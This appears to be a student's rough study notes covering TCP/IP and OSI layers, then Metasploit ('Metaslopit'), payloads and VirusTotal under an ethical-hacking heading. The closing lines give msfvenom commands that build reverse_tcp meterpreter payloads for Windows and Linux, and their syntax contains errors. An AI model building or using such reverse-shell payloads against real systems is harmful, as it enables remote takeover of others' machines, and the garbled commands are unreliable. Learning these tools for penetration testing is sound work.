TCP-transmission control protocol.
IP- internet protocol.

both are communication protocol  suite.
IP- addressing (where to send data)
TCP- delivery(ensures correct data transfer)

IP handles addressing and routing .each devices has unique IP address.\
TCP- Ensures reliable communication. break into packets. Error checking data reordering ,no data loss.

how TCP/IP works?
1.data is created.
2.TCP divides into packets.
3.IP address destination.
4.data travels network.
5.receiver gets packets.
6.TCP reassemble.

TCP/IP:
application   ---> HTTP, FTP, DNS
transport --->TCP, UDP
internet --> IP, ICMP
network access ---> ethernet, wifi

OSI models ---> 7layers
TCP/IP ---> 4 layers
1.application layer
  includes OSI layer 
layer 7--> application
layer 6--> presentation
layer 5---> session
example : HTTP, FTP,DNS
2.transport layer (TCP/IP)
layer 4--->transport 
protocol
 example: TCP(reliable),UDP (fast)
3.internet layere:
layer 3--> network 
example: IP/routing
4. Network access layer 
layer 2--> data link
layer 1---> physical
example: ethernet. wifi.

Metaslopit --> it is powerful penetration testing tool.
---> it has pre build module tracking tool.
 
what type of hacking?
this tool is used to exploiting the protocol & services
exploit the windows & linux , mobile at hacking.

PAYLOAD :
payload is necessary for hacking any of system to hack.
payload--->malicious, application , unsafe.
Window exploitation---> window hacking [.exe] file format is used to hack for windows &[.bat] also being used there to hack .
linux ---> linux is hacked by using [.sh] file format.
mobile----> it's uses the application format in[.apk].
 there are some commands used for hacking like [ msfconsole, msfvenom].
msf console--> to calling the metaslopitable tool.
msfvenom---> it's used to create payload application for hacking.
 
virus total--> virus total is used for checking the file, application is that used to check malicious or not. like security.

ROLE:
PENETRATION TESTER: ETHICAL HACKING
Windows payload creation :
command :msfvenom -p window/meterpreter/reverse_tcp LHOSTS =IP -f exe -o file.exe  => used for windows haacking.
command: msfvenom -p linux/meterpreter/reverse_tcp LHOSTS =IP -f sh -o file.sh ==> used for linux hacking.
